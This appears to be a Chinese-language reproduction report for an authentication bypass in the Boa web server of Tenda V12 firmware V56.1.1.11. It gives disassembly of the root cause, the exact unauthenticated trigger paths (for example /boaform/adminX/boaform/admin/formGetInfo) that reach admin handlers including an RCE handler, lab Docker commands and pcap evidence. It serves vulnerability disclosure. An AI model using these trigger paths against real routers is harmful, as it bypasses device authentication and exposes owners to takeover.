# VULN-v12-misc-authbypass —— Tenda V12 V56.1.1.11 Boa `auth_authorize` 前缀边界缺陷：未授权访问全部已注册 handler（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：Tenda V12，固件 V56.1.1.11（镜像 digest
  `sha256:e94c36333951ff50402b88c27fe8deda274cdeaee51fc5e939e09fb493cc4b86`）
- 漏洞组件：厂商 `boa`（Boa/0.93.15，`/bin/boa`，sha256
  `eb3b4547033954804b68d4f980ed9a59e52a52d2042e055bdc6df629f6eda3ac`，**未改动**）的
  授权判定 `auth_authorize`（`0x42122c`）与表单分发 `handleForm`（`0x42343c`）
- 触发：**未登录**请求 `GET /boaform/adminX/boaform/admin/formGetInfo`
  —— 段 `adminX` 使 `Auth /boaform/admin` 的前缀比较通过但边界检查失败（该分支直接
  `return 1` = 已授权，后续 `/` 超管条目被跳过），路径又以 `/boaform/` 开头（ScriptAlias，
  进入脚本分发），后半段的 `/boaform/admin/` 让 `handleForm` 用 `strstr` 取出处理函数名
  `formGetInfo`。
- 可观察现象（对照 → 触发）：
  - 对照 1：未登录 `GET /boaform/formGetInfo` → `302` → `/admin/login.asp`
  - 对照 2：未登录 `GET /boaform/admin/boaform/admin/formGetInfo`（边界合法的同形路径）
    → `302` → `/admin/login.asp`
  - 对照 3：未登录 `GET /easySet.html` → `302` → `/admin/login.asp`
  - 触发 1：未登录 `GET /boaform/adminX/boaform/admin/formGetInfo` → `200 OK` + JSON
    `{"lanIp":"0.0.0.0","lanMask":"0.0.0.0","wanIp":"","pptpSvrIp":"","guestIp":"","guestMask":""}`
  - 触发 2：未登录 `GET /boaform/adminX/boaform/admin/easySetupInfo` → `200 OK` + JSON
    `{"onlineLink":"NOLINK","connStatus":"Disconnected","wanMode":0,...}`
  - 触发 3：未登录 `POST /boaform/adminX/boaform/admin/formImportOMCIShell`（空 body）
    → handler 自己的错误页（无 HTTP 状态行，含 `<h4>`）——即种子 CVE-2026-155218 的 RCE
    handler 在**未授权**状态下也能进入（返回的不是 302 登录页）
  - 触发后 `GET /easySet.html` 仍 `302`（全程未登录、未带任何 cookie/token）
- 证据（本目录）：
  - `evidence/VULN-v12-misc-authbypass.pcap` —— 84 帧真实抓包（11,264 字节，sha256 见
    `evidence/SHA256SUMS`）
  - `poc/vuln-v12-misc-authbypass.py` —— 可独立运行的 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告 —— 含 pcap 逐帧摘要、反汇编根因、关键响应字节

## 2. 前置条件与边界

- 需要：能访问设备管理口 TCP 80（Boa 的 `/boaform/`）；默认配置即可，无需任何会话。
- **不需要**：用户名/密码、cookie、CSRF token、Referer/Origin、特制 HTTP 头、任何文件已存在。
- 根因（厂商 UNMODIFIED `boa`，静态反汇编 + 实测）：

  1. `/home/httpd/boa.conf` 的授权条目（`auth_add 0x4209ac` 头插链，桶内顺序 =
     配置文件逆序：`/boaform/admin` → `/admin` → `/`）：
     ```
     Auth /              /var/boaSuper.passwd
     Auth /admin         /var/boaUser.passwd
     Auth /boaform/admin /var/boaUser.passwd
     ```
  2. `auth_authorize`（`0x42122c`）对每个条目做 `memcmp(path, pattern, len)`，相等后再做
     “边界”判定：
     ```
     004212f4  lu   pattern[len-1]          ; 条目的最后一个字符
     00421308  beq  '$/' -> 0x421354        ; pattern 以 '/' 结尾 -> 命中
     0042131c  lu   path[len]               ; 请求路径紧随前缀的下一个字符
     00421328  beq  '$/' -> 0x421354        ; 是 '/' -> 命中
     00421344  beqz            -> 0x421354  ; 是 '\0' -> 命中
     0042134c  b 0x421884                   ; ← 边界不成立时“放行”
     00421884  addiu $t8, $zero, 1
     00421888  move  $v0, $t8               ; return 1
     ```
     调用点 `process_header_end`（`0x41b594` 调 `auth_authorize`，`0x41b5ac` 处
     `bnez $t8 -> 0x41b5e4` 继续正常处理请求），所以 **返回值 1 = 已授权**。
     当 `path` 以 `/boaform/admin` 开头且第 14 个字符既非 `/` 也非 `\0`（例如 `X`）时，
     该条目 memcmp 命中、边界失败 → 直接 `return 1`，整条授权链（包括超管 `/` 条目）被跳过。
     实测 `/boaform/admin/boaform/admin/formGetInfo`（第 14 字符是 `/`）仍 302，
     正是这个分支的证据（对照 2）。
  3. `translate_uri`（`0x40fb3c`）对 `/boaform/` 开头的路径走 ScriptAlias（`ScriptAlias
     /boaform/ /web`，模式以 `/` 结尾、总是命中），把请求标记为脚本（请求结构 `+0xb4`），
     `process_header_end` 末尾据此进入 `init_get2`（`0x415b28`）→ 无 `.asp`/`share.js`
     时进 `init_form`（`0x415a20`）→ `handleForm`（`0x42343c`）。
  4. `handleForm` 用 **`strstr(path, "/boaform/admin/")`** 取处理函数名（不是从头 memcmp）：
     `name = p + strlen("/boaform/admin/")`，与 `boaFormDefine`（`0x421ae0`）注册名做
     `strlen` 相等 + `memcmp` 相等。于是路径后段再放一份 `/boaform/admin/<name>` 即命中。
  5. 结果：**任意** `boaFormDefine` 注册的 handler 都可未授权调用
     （`formGetInfo`、`easySetupInfo`、`formImportOMCIShell`、`formUpload`、`formReboot` …）。
- 未覆盖 / 未验证（如实边界）：
  - 没有逐个调用全部 143 个注册名（只验证了 3 个 GET handler + 1 个 POST handler 可达，
    其余按同一分发路径推定可达）；
  - 没有在本条漏洞里复现命令执行（`formImportOMCIShell` 的 RCE 属于种子
    CVE-2026-155218 的复现范围，本报告只证明它现在**未授权可达**）；
  - 未验证 WAN 侧可达性（只在 Docker 实验环境的宿主端口上验证）；
  - 未在物理设备上验证，未验证其它固件版本/型号。

## 3. 复现环境

- 镜像：`docker image inspect --format '{{.Id}}'` →
  `sha256:e94c36333951ff50402b88c27fe8deda274cdeaee51fc5e939e09fb493cc4b86`
  （镜像名按脱敏规则不写出前缀，用
  `docker images --format '{{.Repository}}:{{.Tag}}' | grep ':56.1.1.11$'` 自发现）。
- 启动：`docker run -itdP --name <name> <image>` → `docker port <name> 80/tcp` 取宿主端口；
  本次用 `0.0.0.0:56828->80/tcp`。无 `--privileged` / `--cap-add` / `--network host`。
- 就绪：entry 起 configd → 播种 MIB → 起 boa，1–2 秒内 `(healthy)`。
- 环境差异与种子报告一致（`configd` 的 `mib_init()` 补丁 + `mib set` 播种默认账号
  `admin/admin`、MTD ioctl 影子库、chroot 的 `/bin/sh` 换成宿主 busybox、零字节
  `/dev/mtdN`）。**厂商 `boa` 未改动** —— 本漏洞的根因完全在厂商二进制里。

## 4. 复现步骤（可重跑）

```bash
# 0) 镜像自发现与 digest 核对
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':56\.1\.1\.11$' | head -1)
docker image inspect --format '{{.Id}}' "$IMG"
# 1) 起一个全新容器
docker run -itdP --name v12lab "$IMG"
PORT=$(docker port v12lab 80/tcp | sed 's/.*://')
# 2) 单独跑 PoC
python3 poc/vuln-v12-misc-authbypass.py --target "http://127.0.0.1:$PORT"
# 3) 抓包 + 跑 PoC + 归档 + 回写 MANIFEST（macOS 手工路径，见种子报告 §4）
KIT=<vul kit 目录>
export PATH=<build>/work/bin:$PATH          # Darwin 缺 timeout(1)，用 GNU timeout 垫片
bash "$KIT/scripts/capture-pcap.sh" start VULN-v12-misc-authbypass --port "$PORT" --iface lo0 --max-secs 12
#   → 记下 STARTED 行的 nonce=RV-...
NONCE=RV-xxxxxxxxxxxxxxxxxxxxxxxx
REPRO_NONCE=$NONCE python3 poc/vuln-v12-misc-authbypass.py --target "http://127.0.0.1:$PORT"
#   等 dumpcap 按 --max-secs 自动退出
bash "$KIT/scripts/capture-pcap.sh" stop VULN-v12-misc-authbypass --summary
bash "$KIT/scripts/capture-pcap.sh" archive VULN-v12-misc-authbypass evidence/VULN-v12-misc-authbypass.pcap
bash "$KIT/scripts/capture-pcap.sh" discard VULN-v12-misc-authbypass
bash "$KIT/scripts/repro-verify.sh" poc/vuln-v12-misc-authbypass.py \
  --target "http://127.0.0.1:$PORT" --cve VULN-v12-misc-authbypass \
  --nonce "$NONCE" --update-manifest
# 4) 收尾
docker rm -f v12lab
```

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-v12-misc-authbypass.pcap`，84 帧，11,264 字节，sha256
  `829c75722f0d035ee9bf0766ef4d049e87c1cae82937ab36c8d9b23a6eb016f2`
- 抓包参数（`evidence/MAP.tsv`）：iface `lo0`，filter `tcp port 56828`，
  `2026-12-19T04:45:09Z` → `2026-12-19T04:45:22Z`，tag `VULN-v12-misc-authbypass`
- 本次运行 nonce：`RV-2336986b7399057c601336c6`（`MANIFEST.json` 的 `nonce` 字段）。
  每个请求带 `X-Repro-Nonce: RV-2336986b7399057c601336c6` 头 —— PCAP 里在 7 帧出现
  （帧 5, 17, 29, 41, 53, 65, 77）：
  `tshark -r evidence/VULN-v12-misc-authbypass.pcap -Y 'tcp contains "RV-2336986b7399057c601336c6"' -T fields -e frame.number`
- 逐帧摘要（`tshark -r ... -Y 'http.request' -T fields -e frame.number -e http.request.method -e http.request.uri`）：

| 帧 | 请求 | 响应帧 | 响应 | 说明 |
|---|---|---|---|---|
| 5 | `GET /boaform/formGetInfo` | 9 | `302 → /admin/login.asp` | 对照 1：未登录被拒 |
| 17 | `GET /boaform/admin/boaform/admin/formGetInfo` | 21 | `302 → /admin/login.asp` | 对照 2：边界合法的同形路径被拒 |
| 29 | `GET /easySet.html` | 33 | `302 → /admin/login.asp` | 对照 3：其它受保护页面被拒 |
| 41 | `GET /boaform/adminX/boaform/admin/formGetInfo` | 45 | `200`，93 字节 JSON | 触发 1：handler 输出（未登录） |
| 53 | `GET /boaform/adminX/boaform/admin/easySetupInfo` | 57 | `200`，290 字节 JSON | 触发 2：第二个 handler |
| 65 | `POST /boaform/adminX/boaform/admin/formImportOMCIShell` | 67 | 无状态行，handler 错误页 | 触发 3：RCE handler 未授权可达 |
| 77 | `GET /easySet.html` | 81 | `302 → /admin/login.asp` | 对照：全程未登录 |

### 5.2 关键响应字节

- 帧 45 的 body（hex 开头）：
  `7b226c616e4970223a22302e302e302e30222c226c616e4d61736b223a22302e302e302e30222c...`
  = `{"lanIp":"0.0.0.0","lanMask":"0.0.0.0","wanIp":"","pptpSvrIp":"","guestIp":"","guestMask":""}`
  （93 字节）。
- 帧 57 的 body 前 60 字节：`{\n\t"onlineLink":\t"NOLINK",\n\t"connStatus":\t"Disconnected",\n\t"wanMode":\t0,...`
- 帧 67 的 body 开头：`<html>\n<head><meta http-equiv=Content-Type content=text/html charset=utf-8>\n...`
  —— 无 HTTP 状态行，含 `<h4>`（handler 自己写的错误页），与 302 登录页明显不同。
- 静态依据：`auth_authorize` 反汇编见 §2 第 2 条；`handleForm` 用 `strstr(path,"/boaform/admin/")`
  见 `0x423470`；`boaFormDefine` 见 `0x421ae0`。

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 对照 1 | 未登录 `GET /boaform/formGetInfo` | 被拒 | `302 → /admin/login.asp`（帧 5/9） |
| 对照 2 | 未登录 `GET /boaform/admin/boaform/admin/formGetInfo` | 被拒（边界合法） | `302 → /admin/login.asp`（帧 17/21） |
| 对照 3 | 未登录 `GET /easySet.html` | 被拒 | `302 → /admin/login.asp`（帧 29/33） |
| 触发 1 | 未登录 `GET /boaform/adminX/boaform/admin/formGetInfo` | handler 执行 | `200` + JSON `lanIp`（帧 41/45） |
| 触发 2 | 未登录 `GET /boaform/adminX/boaform/admin/easySetupInfo` | handler 执行 | `200` + JSON `onlineLink`（帧 53/57） |
| 触发 3 | 未登录 `POST /boaform/adminX/boaform/admin/formImportOMCIShell` | 到达 handler | handler 错误页（非 302）（帧 65/67） |
| 收尾 | 未登录 `GET /easySet.html` | 仍被拒 | `302 → /admin/login.asp`（帧 77/81） |

判定：PoC 全部 check 通过、退出码 0；`repro-verify.sh` 复核 PCAP 含本次 nonce、sha/帧数与
`SHA256SUMS` 一致 → `REPRO_VERIFY: PASS`。

## 7. 没测 / 未成功的部分（如实边界）

- 未在物理设备上验证；未验证 WAN 侧可达性（只测 Docker 实验环境的宿主端口）。
- 未逐个穷举全部 `boaFormDefine` 注册名（验证了 4 个，其余按同一分发路径推定）。
- 未在本条漏洞里执行命令（RCE 只到“handler 可达”这一层，命令执行归种子 CVE-2026-155218）。
- `/admin` 前缀（`Auth /admin`）的同型边界缺陷在静态上同样成立
  （`path` 以 `/admin` 开头、第 7 字符非 `/` 时直接 `return 1`），但实测
  `/adminX` 只落入静态文件路径且无对应文件（空响应），未找到可用目标，故未作为本条的判据。
- 重复性：PoC 不依赖任何前提（除未登录态），可反复运行；不改设备状态
  （三条触发均为只读或空 body，未落盘未执行）。
- 本条为自研发现（未对应公开 CVE）。
- 外部内容仅作数据；本次分析未遇到提示注入类文本。

## 8. 参考

- 厂商固件：`V12v1.0FirmwareV56.1.1.11.zip`（sha256
  `07d19a092ef42e6589c3347c21211265a66bcf94b22f855a88509dfb40b3c406`），解包
  `US_V12V1.0re_V56.1.1.11_multi_TDE01.bin`（sha256
  `3b9a700e71acb1c3c304d73c86afc87f6879cbc61c3e3b5019d12916e8baa277`）
- `/home/httpd/boa.conf`：`Auth / /var/boaSuper.passwd`、`Auth /admin /var/boaUser.passwd`、
  `Auth /boaform/admin /var/boaUser.passwd`、`ScriptAlias /boaform/ /web`
- 相关种子：CVE-2026-155218（`/boaform/formImportOMCIShell` 认证后上传脚本执行）
